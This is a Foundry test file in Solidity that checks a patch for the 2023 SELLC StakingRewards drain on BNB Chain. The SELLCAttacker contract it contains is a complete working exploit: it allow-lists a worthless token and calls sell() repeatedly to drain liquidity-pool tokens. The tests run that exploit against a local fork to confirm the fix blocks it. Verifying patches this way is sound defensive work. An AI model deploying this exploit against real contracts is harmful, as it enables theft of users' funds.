// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the SELLC StakingRewards drain (May 2023).
//
// The fix (patch/fix.diff) is the sell()/addLiquidity() change from the project's
// redeployed StakingRewards (0xeaf83465…): sell() requires a recorded stake of at
// least 100 ether and pays token1 only when it is USDT or SELLC, and addLiquidity()
// no longer writes listToken. The patched runtime in patch/runtime/<address>.hex is
// built by crypto-training's scripts/build-poc-patch.mjs and is the code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-05-SELLC_exp --match-path test/SELLC_patch.sol -vv

interface IStakingRewardsPatch {
    function addLiquidity(address _token, address token1, uint256 amount1) external;
    function sell(address token, address token1, uint256 amount) external;
    function users(address token, address account) external view returns (uint256 mnu, uint256 yz, uint256 tz);
    function listToken(address token) external view returns (bool);
}

IStakingRewardsPatch constant SR = IStakingRewardsPatch(0x274b3e185c9c8f4ddEF79cb9A8dC0D94f73A7675);

/// The DeFiHackLabs attack from test/SELLC_exp.sol, moved into its own contract so it
/// can run against both the original and the etched runtime. The contract is also the
/// worthless ERC20 that addLiquidity allow-lists.
contract SELLCAttacker {
    IERC20 WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 QIQI = IERC20(0x8121D345b16469F38Bd3b82EE2a547f6Be54f9C9);
    IERC20 SELLC = IERC20(0xa645995e9801F2ca6e2361eDF4c2A138362BADe4);
    IUniswapV2Factory Factory = IUniswapV2Factory(0x2c37655f8D942f2411d9d85a5FE580C156305070);
    Uni_Router_V2 Router = Uni_Router_V2(0xBDDFA43dbBfb5120738C922fa0212ef1E4a0850B);
    Uni_Router_V2 officalRouter = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IStakingRewardsPatch StakingRewards = SR;
    Uni_Pair_V2 SellQILP = Uni_Pair_V2(0x4cd4Bf5079Fc09d6989B4b5B42b113377AD8d565);
    Uni_Pair_V2 customLP;
    SHITCOIN MYTOKEN;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function run() external {
        init();
        init2();
        process(23);
    }

    function init() internal {
        WBNB.approve(address(officalRouter), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(SELLC);
        officalRouter.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            3 * 1e18, 0, path, address(this), block.timestamp
        );
        SELLC.approve(address(Router), type(uint256).max);
        QIQI.approve(address(Router), type(uint256).max);
        Router.addLiquidity(
            address(SELLC),
            address(QIQI),
            SELLC.balanceOf(address(this)),
            QIQI.balanceOf(address(this)),
            0,
            0,
            address(this),
            block.timestamp
        );
        MYTOKEN = new SHITCOIN();
        MYTOKEN.mint(1 * 1e18);
        this.mint(100);
        this.approve(address(StakingRewards), type(uint256).max);
        StakingRewards.addLiquidity(address(this), address(MYTOKEN), 1e18);
        Factory.createPair(address(this), address(SellQILP));
        this.mint(1_000_000);
        this.approve(address(Router), type(uint256).max);
        SellQILP.approve(address(Router), type(uint256).max);
        Router.addLiquidity(
            address(this), address(SellQILP), 1_000_000, SellQILP.balanceOf(address(this)), 0, 0, address(this), block.timestamp
        );
        customLP = Uni_Pair_V2(Factory.getPair(address(this), address(SellQILP)));
    }

    function init2() internal {
        this.mint(type(uint256).max);
        this.transfer(address(0x000000000000000000000000000000000000dEaD), 1000);
        for (uint256 i; i < 10; i++) {
            uint256 SellQILPAmount = SellQILP.balanceOf(address(customLP));
            address[] memory path = new address[](2);
            path[0] = address(this);
            path[1] = address(SellQILP);
            uint256 swapAmountIn = Router.getAmountsIn(SellQILPAmount * 99 / 100, path)[0] * 2;
            StakingRewards.sell(address(this), address(SellQILP), swapAmountIn);
            Router.addLiquidity(
                address(this),
                address(SellQILP),
                100 * 1e18,
                SellQILP.balanceOf(address(this)),
                0,
                0,
                address(this),
                block.timestamp
            );
        }
    }

    function process(uint256 amount) internal {
        uint256 SellQILPAmount = SellQILP.balanceOf(address(customLP));
        address[] memory path = new address[](2);
        path[0] = address(this);
        path[1] = address(SellQILP);
        uint256 swapAmountIn = Router.getAmountsIn(SellQILPAmount * 99 / 100, path)[0] * 2;
        for (uint256 i; i < amount; i++) {
            StakingRewards.sell(address(this), address(SellQILP), swapAmountIn);
        }
        SellQILP.transfer(address(SellQILP), SellQILP.balanceOf(address(this)));
        SellQILP.burn(address(this));
        SELLCToWBNB();
    }

    function SELLCToWBNB() internal {
        SELLC.approve(address(officalRouter), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(SELLC);
        path[1] = address(WBNB);
        officalRouter.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            SELLC.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool) {
        allowance[sender][msg.sender] -= amount;
        balanceOf[sender] -= amount;
        balanceOf[recipient] += amount;
        return true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address recipient, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[recipient] += amount;
        return true;
    }

    function mint(uint256 amount) external {
        balanceOf[msg.sender] += amount;
    }

    function totalSupply() external view returns (uint256) {
        return 100;
    }
}

contract SHITCOIN {
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    string public name = "SHIT COIN";
    string public symbol = "SHIT";
    uint8 public decimals = 18;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function transfer(address recipient, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[recipient] += amount;
        emit Transfer(msg.sender, recipient, amount);
        return true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool) {
        balanceOf[sender] -= amount;
        balanceOf[recipient] += amount;
        emit Transfer(sender, recipient, amount);
        return true;
    }

    function mint(uint256 amount) external {
        balanceOf[msg.sender] += amount;
        totalSupply += amount;
        emit Transfer(address(0), msg.sender, amount);
    }
}

contract SELLCPatchTest is Test {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant QIQI = IERC20(0x8121D345b16469F38Bd3b82EE2a547f6Be54f9C9);
    IERC20 constant SELLC = IERC20(0xa645995e9801F2ca6e2361eDF4c2A138362BADe4);
    Uni_Pair_V2 constant SellQILP = Uni_Pair_V2(0x4cd4Bf5079Fc09d6989B4b5B42b113377AD8d565);
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant FACTORY = 0x2c37655f8D942f2411d9d85a5FE580C156305070;
    string constant PATCHED_RUNTIME = "patch/runtime/0x274b3e185c9c8f4ddef79cb9a8dc0d94f73a7675.hex";
    // The test contract's nonce-1 CREATE address already has code in the fork dump.
    bytes32 constant ATTACKER_SALT = keccak256("2023-05-SELLC-patch");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_092_673);
        vm.label(address(SR), "StakingRewards");
        vm.label(address(SellQILP), "SellQILP");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(SR), code);
    }

    function _deployAttacker() internal returns (SELLCAttacker attacker) {
        attacker = new SELLCAttacker{salt: ATTACKER_SALT}();
    }

    function _attack() internal returns (SELLCAttacker attacker, uint256 lpBefore) {
        lpBefore = SellQILP.balanceOf(address(SR));
        attacker = _deployAttacker();
        deal(address(WBNB), address(attacker), 3 * 1e18);
        deal(address(QIQI), address(attacker), 3188 * 1e18);
        attacker.run();
    }

    /// users[token][account].tz. Ownable._owner is slot 0; users is slot 11.
    function _tzSlot(address token, address account) internal pure returns (bytes32) {
        bytes32 inner = keccak256(abi.encode(token, uint256(11)));
        return bytes32(uint256(keccak256(abi.encode(account, inner))) + 2);
    }

    /// Control: the unpatched contract pays its SellQILP out to the attacker.
    function test_vulnerable_exploitDrainsLp() public {
        (SELLCAttacker attacker, uint256 lpBefore) = _attack();
        uint256 lpAfter = SellQILP.balanceOf(address(SR));
        uint256 wbnb = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB", wbnb, 18);
        emit log_named_decimal_uint("vulnerable: StakingRewards SellQILP before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable: StakingRewards SellQILP after", lpAfter, 18);
        assertGt(wbnb, 300 ether, "vulnerable run should cash out well above the 3 WBNB seed");
        assertLt(lpAfter, lpBefore / 5, "vulnerable StakingRewards should lose most of its LP");
        assertTrue(SR.listToken(address(attacker)), "original addLiquidity lists the attacker's own token");
    }

    /// The same attack reverts on the stake check and the custodied LP stays put.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 lpBefore = SellQILP.balanceOf(address(SR));
        SELLCAttacker attacker = _deployAttacker();
        deal(address(WBNB), address(attacker), 3 * 1e18);
        deal(address(QIQI), address(attacker), 3188 * 1e18);
        vm.expectRevert(bytes(""));
        attacker.run();
        emit log_named_decimal_uint("patched: StakingRewards SellQILP", SellQILP.balanceOf(address(SR)), 18);
        assertEq(SellQILP.balanceOf(address(SR)), lpBefore, "custodied LP must not move");
        assertEq(WBNB.balanceOf(address(attacker)), 3 ether, "seed WBNB is unspent because the attack reverted");
    }

    /// Root cause, isolated from the new stake check: give the attacker a recorded stake of
    /// 100 ether in its own token so the tz check passes, then run the same attack. It still
    /// reverts, because the patched addLiquidity no longer lists the attacker's token (and
    /// SellQILP is not an allowed payout token).
    function test_patched_stakedAttackerStillBlocked() public {
        _applyPatch();
        uint256 lpBefore = SellQILP.balanceOf(address(SR));
        SELLCAttacker attacker = _deployAttacker();
        vm.store(address(SR), _tzSlot(address(attacker), address(attacker)), bytes32(uint256(100 ether)));
        (, , uint256 tz) = SR.users(address(attacker), address(attacker));
        assertEq(tz, 100 ether, "stake gate is satisfied for the attacker");
        deal(address(WBNB), address(attacker), 3 * 1e18);
        deal(address(QIQI), address(attacker), 3188 * 1e18);
        vm.expectRevert(bytes(""));
        attacker.run();
        emit log_named_decimal_uint("patched (staked attacker): StakingRewards SellQILP", SellQILP.balanceOf(address(SR)), 18);
        assertEq(SellQILP.balanceOf(address(SR)), lpBefore, "custodied LP must not move");

        // The listing removal on its own: a self-listed token stays unlisted, so even a
        // staked caller cannot sell it.
        address mallory = makeAddr("mallory");
        SHITCOIN tokenA = new SHITCOIN{salt: keccak256("2023-05-SELLC-patch-A")}();
        SHITCOIN tokenB = new SHITCOIN{salt: keccak256("2023-05-SELLC-patch-B")}();
        vm.startPrank(mallory);
        tokenA.mint(100 ether);
        tokenB.mint(1 ether);
        SR.addLiquidity(address(tokenA), address(tokenB), 1 ether);
        vm.stopPrank();
        assertFalse(SR.listToken(address(tokenA)), "patched addLiquidity does not list the caller's token");
        vm.store(address(SR), _tzSlot(address(tokenA), mallory), bytes32(uint256(100 ether)));
        vm.expectRevert(bytes(""));
        vm.prank(mallory);
        SR.sell(address(tokenA), address(SellQILP), 1);
        assertEq(SellQILP.balanceOf(address(SR)), lpBefore, "custodied LP must not move");
    }

    /// A user with a recorded QIQI stake can sell QIQI for SELLC. They cannot be paid in SellQILP.
    function test_patched_stakerSellsQiqiForSellc() public {
        _applyPatch();
        // The sparse fork dump never captured these constructor-written slots (only
        // slot 1, IRouters, is present). USDT and SELLC have no setter. listToken[QIQI]
        // is set true in the constructor. Write those real values back before sell().
        vm.store(address(SR), bytes32(uint256(2)), bytes32(uint256(uint160(USDT))));
        vm.store(address(SR), bytes32(uint256(3)), bytes32(uint256(uint160(address(SELLC)))));
        vm.store(address(SR), keccak256(abi.encode(address(QIQI), uint256(12))), bytes32(uint256(1)));
        // Factory getPair (slot 2) is stored both ways on chain. The dump only has
        // getPair[SELLC][QIQI]; the reverse is the same SellQILP pair.
        bytes32 qiqiInner = keccak256(abi.encode(address(QIQI), uint256(2)));
        vm.store(FACTORY, keccak256(abi.encode(address(SELLC), qiqiInner)), bytes32(uint256(uint160(address(SellQILP)))));

        address alice = makeAddr("alice");
        assertTrue(SR.listToken(address(QIQI)), "QIQI is the constructor-listed token");
        // alice's stake is written directly. stake() cannot run in this dump: it prices
        // SELLC through PancakeSwap's WBNB/USDT pair, which the dump does not contain, and
        // it needs a referrer with tz > 0 (or the owner, slot 0), which the dump also lacks.
        vm.store(address(SR), _tzSlot(address(QIQI), alice), bytes32(uint256(100 ether)));
        (, , uint256 tz) = SR.users(address(QIQI), alice);
        assertEq(tz, 100 ether, "recorded stake");

        uint256 lpBefore = SellQILP.balanceOf(address(SR));
        vm.expectRevert(bytes(""));
        vm.prank(alice);
        SR.sell(address(QIQI), address(SellQILP), 1 ether);
        assertEq(SellQILP.balanceOf(address(SR)), lpBefore, "LP payout is rejected before any transfer");

        // StakingRewards holds no SELLC in the dump, so sell() takes its designed
        // removeLiquidity branch: it pulls 0.7% of its SellQILP to fund the payout.
        uint256 amount = 1000 ether;
        assertEq(SELLC.balanceOf(address(SR)), 0, "payout is funded by removeLiquidity");
        deal(address(QIQI), alice, amount);
        vm.prank(alice);
        QIQI.approve(address(SR), type(uint256).max);

        uint256 aliceSellcBefore = SELLC.balanceOf(alice);
        uint256 aliceLpBefore = SellQILP.balanceOf(alice);
        vm.prank(alice);
        SR.sell(address(QIQI), address(SELLC), amount);

        uint256 got = SELLC.balanceOf(alice) - aliceSellcBefore;
        emit log_named_decimal_uint("patched: alice SELLC received", got, 18);
        emit log_named_decimal_uint("patched: StakingRewards SellQILP after honest sell", SellQILP.balanceOf(address(SR)), 18);
        assertGt(got, 0, "staker is paid in SELLC");
        assertEq(SellQILP.balanceOf(alice), aliceLpBefore, "staker is not paid in LP");
        assertEq(SellQILP.balanceOf(address(SR)), lpBefore - lpBefore * 7 / 1000, "honest sell removes only the designed 0.7% of LP");
    }
}
